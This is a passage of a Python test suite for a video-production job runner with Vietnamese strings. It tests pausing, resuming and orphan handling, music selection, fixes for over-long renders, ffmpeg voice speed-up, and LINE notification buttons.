    monkeypatch.setattr(orphans, "cached", lambda ttl_s=5.0: [{"pid": 10, "job": "0002", "gpu": True}])
    r._resume_after_orphans()
    assert store.get("0002")["state"] == "paused"                          # still running
    monkeypatch.setattr(orphans, "cached", lambda ttl_s=5.0: [])
    monkeypatch.setattr(orphans, "last_scan_ok", lambda: False)             # `ps` failed: [] means unknown → keep waiting
    r._resume_after_orphans()
    assert store.get("0002")["state"] == "paused"
    monkeypatch.setattr(orphans, "last_scan_ok", lambda: True)
    r._resume_after_orphans()
    assert (store.get("0002")["state"], store.get("0002")["reason"]) == ("queued", "orphan_done")
    assert store.get("0003")["state"] == "paused"


def test_stop_orphan_marks_the_job_first_and_does_not_hold_the_runner(tmp_path: Path, monkeypatch):
    """Dừng a tree: the job is marked orphan_stopped before (no requeue in between), the runner lock is free while the
    tree is stopped (up to ~8 s), and an unknown pid puts the reason back."""
    import threading
    from services.orchestrator import orphans
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    store = Store(tmp_path / "studio.db")
    store.add("0002", "U1")
    store.update("0002", state="paused", stage="assets", reason="orphan_process")
    r = Runner(store, line_api.LineClient(None), "https://x", "k", claude=lambda p, t: ClaudeResult(True), script=lambda a, l: 0)
    item = {"pid": 10, "job": "0002", "what": "ACE-Step (nhạc AI)", "forced": []}
    monkeypatch.setattr(orphans, "scan", lambda *a: [item])
    seen = {}

    def stop(pid):
        seen["reason"] = store.get("0002")["reason"]
        got = []                                                       # another thread (LINE webhook) gets the lock
        t = threading.Thread(target=lambda: got.append(r.exclusive().acquire(timeout=0.5) and r.exclusive().release() is None))
        t.start()
        t.join()
        seen["free"] = got == [True]
        return item
    out, waits = r.stop_orphan(10, stop=stop)
    assert waits and seen == {"reason": "orphan_stopped", "free": True} and store.get("0002")["reason"] == "orphan_stopped"
    store.update("0002", reason="orphan_process")

    def gone(pid):
        raise ValueError("không có")
    with pytest.raises(ValueError):
        r.stop_orphan(10, stop=gone)
    assert store.get("0002")["reason"] == "orphan_process"                 # put back: the tree was not stopped by us


@pytest.mark.skipif(not shutil.which("ffmpeg"), reason="needs ffmpeg")
def test_pick_any_library_track_by_name_with_a_cut(tmp_path: Path, monkeypatch):
    """Bảng job → Nhạc nền → chọn bài: any track (not only the 3 of the LINE list), the person's cut; auto pick prefers
    a track long enough (job 0017 got the newest one, 58 s for a 67 s video)."""
    from services.notify.commands import Command
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    monkeypatch.setenv("STUDIO_MUSIC_DIR", str(tmp_path / "music"))
    _tone(tmp_path / "music" / "long.mp3", 5, 95)
    _tone(tmp_path / "music" / "short.mp3", 0, 30)                  # newest
    job = tmp_path / "0002"
    job.mkdir()
    (job / "script.json").write_text(json.dumps({"duration_s": 57.0}), encoding="utf-8")
    store = Store(tmp_path / "studio.db")
    store.add("0002", "U1")
    store.update("0002", state="waiting_user", stage="assets", reason="music_choice")
    r = Runner(store, line_api.LineClient(None), "https://x", "k", claude=lambda p, t: ClaudeResult(True), script=lambda a, l: 0)
    assert r._auto_music(store.get("0002"), source="file")["name"] == "long.mp3"
    assert r.handle(Command("music", job="0002", args={"pick": "track", "track": "nope.mp3"}), "U1").startswith("✘")
    reply = r.handle(Command("music", job="0002", args={"pick": "track", "track": "long.mp3", "from": "0:10", "length": "62"}), "U1")
    choice = json.loads((job / "assets" / "music" / "choice.json").read_text(encoding="utf-8"))
    assert "long.mp3" in reply and (choice["name"], choice["from_s"], choice["length_s"], choice["applied"]) == ("long.mp3", 10.0, 62.0, False)
    assert store.get("0002")["state"] == "queued"



def _long_render(job: Path, video: float, voice: list[float], brief: int = 60) -> None:
    (job / "assets" / "voice").mkdir(parents=True, exist_ok=True)
    (job / "brief.json").write_text(json.dumps({"topic": "Chuyện", "audience": "Gen Z", "duration_s": brief, "platforms": ["tiktok", "reels", "shorts"],
                                                "goal": "follow"}), encoding="utf-8")
    (job / "script.json").write_text(json.dumps({"duration_s": 61.2}), encoding="utf-8")
    rep = json.loads(_from0001("render_report.json").read_text(encoding="utf-8"))       # a real report, made too long
    rep.update(passed=False, duration_s=video, checks=[{"name": f"Thời lượng {brief * 0.9:g}–{brief * 1.1:g}s", "pass": False, "value": f"{video}s"}])
    (job / "render_report.json").write_text(json.dumps(rep), encoding="utf-8")
    (job / "assets" / "voice" / "timings.json").write_text(json.dumps({"voice": "Ngọc Trân", "sections": [
        {"section_id": f"sec_{i}", "file": f"assets/voice/sec_{i}.wav", "duration_s": d} for i, d in enumerate(voice, 1)],
        "total_voice_s": sum(voice)}), encoding="utf-8")


@needs_0001
def test_fix_options_for_a_too_long_video(tmp_path: Path, monkeypatch):
    """Job 0017 (78.8 s for 60 s): fastest first — dùng luôn (0 token) · đọc nhanh ×1.22 (0 token) · viết lại (token)."""
    from services.orchestrator import fixes
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    _long_render(tmp_path / "0017", 78.8, [40.0, 37.84])
    opts = fixes.options("0017", "compose", "qa_failed")
    assert [o["id"] for o in opts] == ["accept", "voice_faster", "rewrite"] and opts[0]["recommended"]
    assert opts[1]["factor"] == 1.22 and opts[1]["cost"] == opts[0]["cost"] == "0 token" and opts[2]["cost"] == "tốn token"
    assert "ngắn hơn ~24%" in opts[2]["label"] and "NGẮN hơn ~24%" in fixes.rewrite_note("0017")
    assert fixes.options("0017", "script", "qa_failed") == [] and fixes.options("0017", "compose", "tool_error") == []
    _long_render(tmp_path / "0018", 70.0, [34.0, 35.0])                 # ×1.07: a faster voice nobody hears → recommended
    o = fixes.options("0018", "compose", "qa_failed")
    assert o[0]["id"] == "voice_faster" and o[0]["recommended"] and not o[1]["recommended"]
    assert opts[0]["label"] == "Chấp nhận rủi ro — dùng bản 79s" and "Đăng được: TikTok, Facebook Reels, YouTube Shorts" in opts[0]["effect"]
    lp = fixes.length_problem("0017")
    assert fixes.platform_line(lp["video_s"], lp["platforms"], 60).startswith("Độ dài 79s: ✓ TikTok (≤ 10 phút) · ✓ Facebook Reels (≤ 90s)")
    _long_render(tmp_path / "0019", 95.0, [60.0, 34.0])                 # over 90 s: Facebook Reels no longer takes it
    o = {x["id"]: x for x in fixes.options("0019", "compose", "qa_failed")}
    assert "KHÔNG đăng được: Facebook Reels (tối đa 90s)" in o["accept"]["effect"] and not o["accept"]["recommended"]
    lp = fixes.length_problem("0019")
    assert "KHÔNG đăng được lên Facebook Reels" in fixes.platform_line(lp["video_s"], lp["platforms"], 60)
    # ADR-0050: over 3 minutes Facebook takes it as a normal Page video (≤ 3600 s), no longer a Reel
    assert [x["id"] for x in fixes.platforms(3601, ["reels"])] == ["reels"] and not fixes.platforms(3601, ["reels"])[0]["ok"]
    assert fixes.platforms(200, ["reels"])[0] == {"id": "reels", "label": "Facebook (video thường)", "max_s": 3600.0, "ok": True}


@needs_0001
@needs_0001
@pytest.mark.skipif(not shutil.which("ffmpeg"), reason="needs ffmpeg")
def test_voice_speed_changes_the_tempo_and_keeps_the_old_voice(tmp_path: Path, monkeypatch):
    import subprocess
    import sys
    from services.orchestrator import versions
    from services.media import voice_speed
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    job = tmp_path / "0017"
    _long_render(job, 78.8, [4.0, 6.0])
    for i, d in ((1, 4), (2, 6)):
        subprocess.run(["ffmpeg", "-v", "error", "-y", "-f", "lavfi", "-i", f"sine=f=300:d={d}", "-ar", "48000",
                        str(job / "assets" / "voice" / f"sec_{i}.wav")], check=True)
    real = subprocess.run
    made = []
    monkeypatch.setattr(voice_speed.subprocess, "run",
                        lambda a, **k: made.append(a) if a[0] == sys.executable else real(a, **k))   # manifest: not under test
    t = voice_speed.speed("0017", 1.25)
    assert abs(t["sections"][0]["duration_s"] - 3.2) < 0.1 and abs(t["sections"][1]["duration_s"] - 4.8) < 0.1
    assert t["speed"] == 1.25 and made and made[0][-1] == "0017" and versions.list_versions("0017", "assets")
    with pytest.raises(ValueError):
        voice_speed.speed("0017", 1.6)


@needs_0001
def test_voice_speed_failure_half_way_changes_nothing(tmp_path: Path, monkeypatch):
    """A failure at section 2 must not leave section 1 sped up: the second try would speed it up twice."""
    import subprocess
    from services.media import voice_speed
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    job = tmp_path / "0017"
    _long_render(job, 78.8, [4.0, 6.0])
    for i, d in ((1, 4), (2, 6)):
        subprocess.run(["ffmpeg", "-v", "error", "-y", "-f", "lavfi", "-i", f"sine=f=300:d={d}", "-ar", "48000",
                        str(job / "assets" / "voice" / f"sec_{i}.wav")], check=True)
    before = {p.name: p.read_bytes() for p in (job / "assets" / "voice").glob("sec_*.wav")}
    timings_before = (job / "assets" / "voice" / "timings.json").read_text()
    real, calls = subprocess.run, []

    def flaky(a, **k):
        if a[0] == "ffmpeg":
            calls.append(a)
            if len(calls) == 2:                                   # the 2nd section
                raise subprocess.CalledProcessError(1, a)
        return real(a, **k)
    monkeypatch.setattr(voice_speed.subprocess, "run", flaky)
    with pytest.raises(subprocess.CalledProcessError):
        voice_speed.speed("0017", 1.25)
    assert {p.name: p.read_bytes() for p in (job / "assets" / "voice").glob("sec_*.wav")} == before
    assert (job / "assets" / "voice" / "timings.json").read_text() == timings_before
    assert not list((job / "assets" / "voice").glob(".*speed*"))          # no temp files left


@needs_0001
def test_runner_does_the_fix_the_person_picked(tmp_path: Path, monkeypatch):
    from services.notify.commands import Command
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    job = tmp_path / "0017"
    _long_render(job, 78.8, [40.0, 37.84])
    store = Store(tmp_path / "studio.db")
    store.add("0017", "U1")
    store.update("0017", state="failed", stage="compose", reason="qa_failed")
    checkpoint.write("0017", "compose", "awaiting_human", artifacts={"render_report": "render_report.json"}, gated=True)
    ran = []
    r = Runner(store, line_api.LineClient(None), "https://x", "k", claude=lambda p, t: ClaudeResult(True), script=lambda a, l: ran.append(a) or 0)
    assert "không còn áp dụng" in r.handle(Command("fix", job="0017", args={"fix": "magic"}), "U1")
    reply = r.handle(Command("fix", job="0017", args={"fix": "voice_faster"}), "U1")
    assert ran[0][4:] == ["services.media.voice_speed", "0017", "--factor", "1.22"] and "dựng + render lại" in reply
    row = store.get("0017")
    assert (row["state"], row["stage"]) == ("queued", "edit") and checkpoint.read("0017", "compose") is None      # render reset
    store.update("0017", state="failed", stage="compose", reason="qa_failed")
    checkpoint.write("0017", "compose", "awaiting_human", artifacts={"render_report": "render_report.json"}, gated=True)
    assert "Tôi chấp nhận" in r.handle(Command("fix", job="0017", args={"fix": "accept"}), "U1")      # LINE: asks once more
    assert store.get("0017")["state"] == "failed" and "Tôi chấp nhận" in json.dumps(r.line.sent[-1], ensure_ascii=False)
    assert "chạy tiếp sang Caption" in r.handle(Command("fix", job="0017", args={"fix": "accept", "confirm": "1"}), "U1")
    acc = json.loads((job / "render_report.json").read_text())["accepted"]                # posting may use it (preflight)
    assert acc["by"] == "human" and acc["checks"] and all(isinstance(x, str) for x in acc["checks"])
    assert checkpoint.read("0017", "compose")["status"] == "completed" and store.get("0017")["state"] == "queued"
    store.update("0017", state="failed", stage="compose", reason="qa_failed")
    assert "viết lại kịch bản" in r.handle(Command("fix", job="0017", args={"fix": "rewrite"}), "U1")
    row = store.get("0017")
    assert (row["state"], row["stage"]) == ("queued", "script") and "NGẮN hơn" in row["feedback"]


def _long_cartoon(job: Path, video: float, voice: list[float]) -> None:
    """A cartoon job (pipelines/animation.yaml) whose render came out too long: job 0056, 77 s for 60 s."""
    (job / "assets" / "voice").mkdir(parents=True, exist_ok=True)
    (job / "brief.json").write_text(json.dumps({"topic": "Chim cánh cụt", "audience": "Gen Z", "duration_s": 60, "goal": "follow",
                                                "platforms": ["tiktok", "reels", "shorts"], "pipeline": "animation",
                                                "cast": ["zip", "niblet"], "aspect": "9:16", "mode": "lesson",
                                                "lesson_kind": "recognize"}), encoding="utf-8")
    (job / "script.json").write_text(json.dumps({"duration_s": 64.6}), encoding="utf-8")
    (job / "render_report.json").write_text(json.dumps({
        "file": "final.mp4", "paths": ["final.mp4"], "duration_s": video, "passed": False, "frames": [], "integrated_lufs": -14.1,
        "checks": [{"name": "Thời lượng 51–69s", "pass": False, "value": f"{video}s"}]}), encoding="utf-8")
    (job / "assets" / "voice" / "timings.json").write_text(json.dumps({
        "provider": "vieneu", "voices": {"zip": "Xuân Vĩnh", "niblet": "Trúc Ly"},
        "sections": [{"section_id": f"l{i:02d}", "who": "zip", "file": f"assets/voice/l{i:02d}.wav", "duration_s": d, "hash": f"h{i}"}
                     for i, d in enumerate(voice, 1)], "total_voice_s": sum(voice)}), encoding="utf-8")


def test_fix_options_for_a_too_long_cartoon(tmp_path: Path, monkeypatch):
    """Job 0056 (2026-12-09): a cartoon rendered 77 s for 60 s and the page said only “công cụ lỗi” — no Chấp nhận rủi ro /
    Đọc nhanh / Viết lại like a story job. Its video step is `render`: the same three fixes there."""
    from services.orchestrator import fixes
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    _long_cartoon(tmp_path / "0056", 77.25, [32.0, 32.11])
    opts = fixes.options("0056", "render", "qa_failed")
    assert [o["id"] for o in opts] == ["accept", "voice_faster", "rewrite"] and opts[0]["recommended"]
    assert opts[1]["factor"] == 1.24 and "phân cảnh → giọng nhân vật" in opts[2]["effect"]
    assert "Xuân Vĩnh, Trúc Ly" in opts[2]["effect"] and "Xuân Vĩnh, Trúc Ly" in fixes.rewrite_note("0056")
    assert fixes.options("0056", "render", "tool_error") == []


def test_runner_does_the_fix_the_person_picked_on_a_cartoon(tmp_path: Path, monkeypatch):
    """A cartoon has no edit / compose video step: accept opens `render`, a faster voice redoes voices → page → video."""
    from services.notify.commands import Command
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    job = tmp_path / "0056"
    _long_cartoon(job, 77.25, [32.0, 32.11])
    store = Store(tmp_path / "studio.db")
    store.add("0056", "U1")

    def failed():
        store.update("0056", state="failed", stage="render", reason="qa_failed")
        for st in ("voices", "compose"):
            checkpoint.write("0056", st, "completed")
    failed()
    ran = []
    r = Runner(store, line_api.LineClient(None), "https://x", "k", claude=lambda p, t: ClaudeResult(True), script=lambda a, l: ran.append(a) or 0)
    reply = r.handle(Command("fix", job="0056", args={"fix": "voice_faster"}), "U1")
    assert ran[0][4:] == ["services.media.voice_speed", "0056", "--factor", "1.24"] and "dựng + render lại" in reply
    row = store.get("0056")
    assert (row["state"], row["stage"]) == ("queued", "voices")
    assert checkpoint.read("0056", "voices") is None and checkpoint.read("0056", "compose") is None
    assert not (job / "render_report.json").exists()                                  # the old video's report → versions/
    _long_cartoon(job, 77.25, [32.0, 32.11])
    failed()
    assert "chạy tiếp sang Caption" in r.handle(Command("fix", job="0056", args={"fix": "accept", "confirm": "1"}), "U1")
    cp = checkpoint.read("0056", "render")
    assert (cp["status"], cp["approved_by"], cp["human_approved"]) == ("completed", "human", True)
    assert checkpoint.read("0056", "compose")["status"] == "completed"               # the page step is not the video step
    assert json.loads((job / "render_report.json").read_text())["accepted"]["checks"] == ["Thời lượng 51–69s"]
    failed()
    assert "viết lại kịch bản" in r.handle(Command("fix", job="0056", args={"fix": "rewrite"}), "U1")
    assert store.get("0056")["stage"] == "script" and checkpoint.read("0056", "render") is None


def test_resume_does_not_render_a_too_long_cartoon_again_as_it_was(tmp_path: Path, monkeypatch):
    """Job 0057 (2026-12-09): Chạy tiếp after the length QA failed rendered the same 73.88 s video and failed again —
    resume says so and points at the fixes; any other failure resumes as before."""
    from services.notify.commands import Command
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    _long_cartoon(tmp_path / "0057", 73.88, [30.0, 31.0])
    store = Store(tmp_path / "studio.db")
    store.add("0057", "U1")
    store.update("0057", state="failed", stage="render", reason="qa_failed")
    r = Runner(store, line_api.LineClient(None), "https://x", "k", claude=lambda p, t: ClaudeResult(True), script=lambda a, l: 0)
    reply = r.handle(Command("resume", job="0057"), "U1")
    assert "render lại y hệt" in reply and "73.9s" in reply and "cách sửa #0057" in reply
    assert store.get("0057")["state"] == "failed"                                     # not queued: nothing would change
    store.update("0057", state="failed", stage="render", reason="tool_error")          # a tool error: worth another go
    assert "chạy tiếp ngay" in r.handle(Command("resume", job="0057"), "U1") and store.get("0057")["state"] == "queued"
    (tmp_path / "0057" / "render_report.json").unlink()                                 # no length problem on record
    store.update("0057", state="failed", stage="render", reason="qa_failed")
    assert "chạy tiếp ngay" in r.handle(Command("resume", job="0057"), "U1")


@pytest.mark.skipif(not shutil.which("ffmpeg"), reason="needs ffmpeg")
def test_voice_speed_on_a_cartoon_makes_no_asset_manifest(tmp_path: Path, monkeypatch):
    """A cartoon has no scene_plan.json: services.media.manifest would fail after the voice files were already changed."""
    import subprocess
    import sys
    from services.media import voice_speed
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    job = tmp_path / "0056"
    _long_cartoon(job, 77.25, [2.0, 3.0])
    for i, d in ((1, 2), (2, 3)):
        subprocess.run(["ffmpeg", "-v", "error", "-y", "-f", "lavfi", "-i", f"sine=f=300:d={d}", "-ar", "48000",
                        str(job / "assets" / "voice" / f"l{i:02d}.wav")], check=True)
    real, made = subprocess.run, []
    monkeypatch.setattr(voice_speed.subprocess, "run", lambda a, **k: made.append(a) if a[0] == sys.executable else real(a, **k))
    t = voice_speed.speed("0056", 1.25)
    assert abs(t["sections"][1]["duration_s"] - 2.4) < 0.1 and made == []
    assert [s["hash"] for s in t["sections"]] == ["h1", "h2"]          # same hash: the voices step keeps these files (no TTS)


def test_a_draft_redone_by_ui_tasks_waits_or_fails_like_the_runner_would(tmp_path: Path, monkeypatch):
    """Job 0054 (2026-12-09): a done job, the voice redone from the web UI (assets.sh --voice opens draft v2 itself) then
    rendered by a UI task, 1000 s for 720 s. Nobody told the runner: it still said "done" — no Duyệt, no "Chấp nhận rủi
    ro", and "Duyệt & phát hành v2" refused (Bản nháp chưa xong). Now the housekeeping settles it: QA failed → failed
    (compose, qa_failed) with the fixes; else paused at the first open step; not while a UI task works on it."""
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    job = tmp_path / "0054"
    job.mkdir()
    (job / "brief.json").write_text(json.dumps({"topic": "Đồng hồ", "audience": "Gen Z", "duration_s": 720, "mode": "story",
                                                "platforms": ["tiktok", "reels", "shorts"], "goal": "follow"}), encoding="utf-8")
    for st in ("intake", "research", "proposal", "script", "scene_plan", "edit"):
        checkpoint.write("0054", st, "completed")
    rep = {"file": "final.mp4", "paths": ["final.mp4"], "frames": [], "passed": False, "duration_s": 1000.14,
           "checks": [{"name": "Thời lượng 648–792s", "pass": False, "value": "1000.14s"}]}
    (job / "render_report.json").write_text(json.dumps(rep), encoding="utf-8")
    checkpoint.write("0054", "assets", "awaiting_human", gated=True)
    checkpoint.write("0054", "compose", "awaiting_human", artifacts={"render_report": "render_report.json"}, gated=True)
    (job / "release.json").write_text(json.dumps({"current": 1, "releases": [{"v": 1}], "draft": {"v": 2, "from": 1, "by": "assets.sh --voice"}}),
                                      encoding="utf-8")
    store = Store(tmp_path / "studio.db")
    store.add("0054", "U1")
    store.update("0054", state="done", stage=None)
    r = Runner(store, line_api.LineClient(None), "https://x", "k", claude=lambda p, t: ClaudeResult(True), script=lambda a, l: 0)
    busy = []
    r.tasks = type("T", (), {"active": lambda self: [{"job_id": j} for j in busy]})()

    def settle():
        r._drafts_at = -1e9                                       # past the throttle
        r._settle_drafts()
        row = store.get("0054")
        return row["state"], row["stage"], row["reason"]

    busy.append("0054")                                           # a UI task still works on it: untouched
    assert settle() == ("done", None, None)
    busy.clear()
    assert settle() == ("failed", "compose", "qa_failed")
    assert any(m["type"] == "JobFailed" and "1000.14s" in m["data"]["detail"] for m in store.messages(20, "0054"))
    from services.orchestrator import fixes                       # the page offers "Chấp nhận rủi ro" now
    assert "accept" in [o["id"] for o in fixes.options("0054", "compose", "qa_failed")]
    r._settle_drafts()                                            # throttled: nothing read for DRAFT_SETTLE_S
    rep.update(passed=True)                                       # rendered again within the length: waits at the first open step
    (job / "render_report.json").write_text(json.dumps(rep), encoding="utf-8")
    store.update("0054", state="done", stage=None, reason=None)
    assert settle() == ("paused", "assets", "draft_edit")
    for st in ("assets", "compose", "package"):                   # everything done: done again
        checkpoint.write("0054", st, "completed")
    assert settle() == ("done", None, None)
    store.update("0054", state="done", stage=None, reason=None)   # no draft: a done job is never looked at
    checkpoint.write("0054", "package", "awaiting_human", gated=True)
    (job / "release.json").write_text(json.dumps({"current": 1, "releases": [{"v": 1}], "draft": None}), encoding="utf-8")
    assert settle() == ("done", None, None)


@needs_0001
def test_line_gets_the_fixes_of_a_failure_as_buttons(tmp_path: Path, monkeypatch):
    """LINE: the ❌ message comes with “🛠 Cách sửa” — the same options as the web UI, ⭐ = recommended first; a tap
    is a postback action=fix."""
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    _long_render(tmp_path / "0017", 78.8, [40.0, 37.84])
    store = Store(tmp_path / "studio.db")
    store.add("0017", "U1")
    r = Runner(store, line_api.LineClient(None), "https://x", "k", script=lambda a, l: 0)
    r._fail(store.get("0017"), "compose", "qa_failed", "QA video chưa đạt: Thời lượng 54–66s: 78.80s")
    msgs = r.line.sent[-1]["messages"]
    assert msgs[0]["type"] == "text" and "Chọn cách sửa ở tin dưới" in msgs[0]["text"]
    body = json.dumps(msgs[1], ensure_ascii=False)
    assert msgs[1]["type"] == "flex" and "Độ dài 79s: ✓ TikTok" in body and "⭐ 1. Chấp nhận rủi ro" in body
    btns = [b["action"] for b in msgs[1]["contents"]["footer"]["contents"]]
    assert [b["data"] for b in btns] == ["action=fix&job=0017&fix=accept", "action=fix&job=0017&fix=voice_faster", "action=fix&job=0017&fix=rewrite"]
    assert btns[0]["label"] == "⭐ Chấp nhận rủi ro" and btns[1]["label"] == "Đọc nhanh ×1.22" and all(len(b["label"]) <= 20 for b in btns)
    cmd = parse_postback("action=fix&job=0017&fix=voice_faster")
    assert (cmd.name, cmd.job, cmd.args) == ("fix", "0017", {"fix": "voice_faster"})
    store.update("0017", state="failed", stage="compose", reason="qa_failed")
    n = len(r.line.sent)
    assert "Đã gửi các cách sửa" in r.handle(parse_text("cách sửa #17"), "U1") and len(r.line.sent) == n + 1   # again, on demand
    r._fail(store.get("0017"), "assets", "tool_error", "assets.sh lỗi")                # no fixes → the old text
    assert len(r.line.sent[-1]["messages"]) == 1 and "resume #0017" in r.line.sent[-1]["messages"][0]["text"]



def test_agent_lane_hands_chat_steps_while_runner_is_busy(tmp_path: Path, monkeypatch):
    """Engine Agent chat: the agent lane (its own thread in app.py) takes the agent's work back and hands the next creative
    step at once — the runner thread may be in a long step of another job. Real work (assets…) stays with the runner."""
    import time as _t
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    monkeypatch.setenv("STUDIO_CREATIVE_MODE", "chat")
    (tmp_path / "0001").mkdir()
    store = Store(tmp_path / "studio.db"); line = line_api.LineClient(None)
    r = Runner(store, line, "https://x", "k", claude=lambda p, t: ClaudeResult(True), script=lambda a, l: 0)
    r.handle(parse_text("video Đêm nay não làm gì?"), "Uowner")
    r._active.add("0099")                                     # the runner thread is inside run() of another job
    assert r.tick_agent()
    assert (store.get("0002")["state"], store.get("0002")["stage"]) == ("waiting_agent", "intake")
    _t.sleep(1.1)
    checkpoint.write("0002", "intake", "completed", artifacts={"brief": "brief.json"})
    r.tick_agent()                                            # picked up → queued → research handed, same tick or the next
    r.tick_agent()
    assert (store.get("0002")["state"], store.get("0002")["stage"]) == ("waiting_agent", "research")
    with r._active_lock:
        r._active.add("0002")                                 # one run() per job: the lane never enters a job in use
    store.update("0002", state="queued")
    assert not r.tick_agent() and store.get("0002")["state"] == "queued"
    r._active.discard("0002")
    monkeypatch.setenv("STUDIO_CREATIVE_MODE", "local")       # not chat → real work: left to the runner thread
    assert not r.tick_agent() and store.get("0002")["state"] == "queued"
    for st in ("research", "proposal", "script", "scene_plan", "assets", "edit", "compose", "package"):
        checkpoint.write("0002", st, "completed")               # every step done (caption by the agent): finish it here
    (tmp_path / "0002" / "render_report.json").write_text(json.dumps({"duration_s": 61.3, "integrated_lufs": -14.2}))
    assert r.tick_agent() and store.get("0002")["state"] == "done"


def test_queue_info_says_what_a_queued_job_waits_for(tmp_path: Path, monkeypatch):
    """Music picked → the job is queued for Tạo asset while the runner finishes a step of another job: the drawer says so."""
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    monkeypatch.setenv("STUDIO_CREATIVE_MODE", "local")
    (tmp_path / "0001").mkdir()
    store = Store(tmp_path / "studio.db")
    r = Runner(store, line_api.LineClient(None), "https://x", "k", claude=lambda p, t: ClaudeResult(True), script=lambda a, l: 0)
    r.handle(parse_text("video Một"), "Uowner")
    r.handle(parse_text("video Hai"), "Uowner")
    store.update("0002", state="running", stage="script")
    q = r.queue_info("0003")
    assert q["next"] == "intake" and q["busy"] == {"job": "0002", "stage": "script"} and q["ahead"] == [] and not q["agent"]
    assert r.queue_info("0002") is None                                   # not queued
    monkeypatch.setenv("STUDIO_CREATIVE_MODE", "chat")
    q = r.queue_info("0003")
    assert q["agent"] and q["busy"] is None                               # Agent chat: handed at once, no waiting


def test_pause_job_drops_a_running_model_call(tmp_path: Path, monkeypatch):
    """0020: “Tạm dừng series” left the episode running and the runner stayed busy for ages. “Tạm dừng job” stops the
    job now — the model call in progress is dropped (it may take 30 min) and the runner is free for the next job."""
    import threading
    import time as _t
    from services.notify.commands import Command
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    monkeypatch.setenv("STUDIO_CREATIVE_MODE", "local")
    (tmp_path / "0001").mkdir()
    store = Store(tmp_path / "studio.db")
    release = threading.Event()
    calls = []

    def slow_local(prompt, timeout):                          # a model that answers after a very long time
        calls.append(prompt)
        release.wait(30)
        return ClaudeResult(True, "quá muộn")
    r = Runner(store, line_api.LineClient(None), "https://x", "k", claude=lambda p, t: ClaudeResult(True),
               script=lambda a, l: 0, local=slow_local)
    r.handle(parse_text("video Một"), "Uowner")
    th = threading.Thread(target=r.tick, daemon=True)
    th.start()
    for _ in range(50):
        if calls:
            break
        _t.sleep(0.1)
    assert calls and store.get("0002")["state"] == "running"
    reply = r.handle(Command("pause", job="0002"), "Uowner")
    assert "Đã tạm dừng job #0002" in reply and "bỏ lượt" in reply
    th.join(5)
    assert not th.is_alive()                                  # runner thread free again, not waiting for the model
    row = store.get("0002")
    assert (row["state"], row["reason"]) == ("paused", "user")
    assert not (tmp_path / "0002" / "brief.json").exists() or checkpoint.read("0002", "intake") is None or \
        checkpoint.read("0002", "intake")["status"] != "completed"          # the late answer is never written
    release.set()
    assert "đang tạm dừng rồi" in r.handle(Command("pause", job="0002"), "Uowner")
    assert "chạy tiếp" in r.handle(Command("resume", job="0002"), "Uowner").lower() and store.get("0002")["state"] == "queued"
    assert parse_text("tạm dừng #2").name == "pause" and parse_text("tạm dừng #2").job == "0002"


def test_paused_model_call_keeps_the_gpu_until_it_really_ends(tmp_path: Path, monkeypatch):
    """“Tạm dừng” during an Ollama call: the runner moves on at once, but the GPU stays taken until that call ends
    (Ollama still holds the VRAM) — assets / render of another job do not start beside it. (Job 0777: a GPU owner name
    no other test uses — a thread left by another test releasing "runner:0002" must not change this one.)"""
    import threading
    import time
    from services.orchestrator import gpu
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    store = Store(tmp_path / "studio.db")
    store.add("0777", "U1")
    r = Runner(store, line_api.LineClient(None), "https://x", "k", claude=lambda p, t: ClaudeResult(True), script=lambda a, l: 0)
    done = threading.Event()

    def slow_model():
        done.wait(5)
        return "answer"
    owner = "runner:0777"
    assert gpu.claim(owner)
    store.update("0777", state="running")
    threading.Timer(0.3, lambda: store.update("0777", state="paused", reason="user")).start()
    from services.orchestrator.runner import JobStopped
    with pytest.raises(JobStopped):
        r._stoppable("0777", slow_model)
    r._release_gpu("0777", owner)
    assert gpu.holder() == "dropped-model:0777" and not gpu.claim("runner:0778")      # still busy
    done.set()
    for _ in range(50):
        if gpu.holder() is None:
            break
        time.sleep(0.05)
    assert gpu.holder() is None
    r._release_gpu("0777", owner)                                                  # nothing dropped: plain release


def test_pause_pressed_while_a_step_runs_is_not_overwritten(tmp_path: Path, monkeypatch):
    """“Tạm dừng” while a step finishes on its own (not killed): the step writes waiting_user / queued after it — the
    runner puts the person's pause back. Chạy tiếp clears it; a cancel is never turned into a pause."""
    from services.notify.commands import Command
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    store = Store(tmp_path / "studio.db")
    store.add("0002", "U1")
    store.update("0002", state="running", stage="compose")
    r = Runner(store, line_api.LineClient(None), "https://x", "k", claude=lambda p, t: ClaudeResult(True), script=lambda a, l: 0,
               stop=lambda j: False)
    assert "tạm dừng" in r.handle(Command("pause", job="0002", args={}), "U1").lower()
    store.update("0002", state="waiting_user")                       # what the step wrote right after
    r._keep_user_pause("0002")
    assert (store.get("0002")["state"], store.get("0002")["reason"]) == ("paused", "user")
    store.update("0002", state="running")
    r.handle(Command("pause", job="0002", args={}), "U1")
    store.update("0002", state="cancelled")
    r._keep_user_pause("0002")
    assert store.get("0002")["state"] == "cancelled"
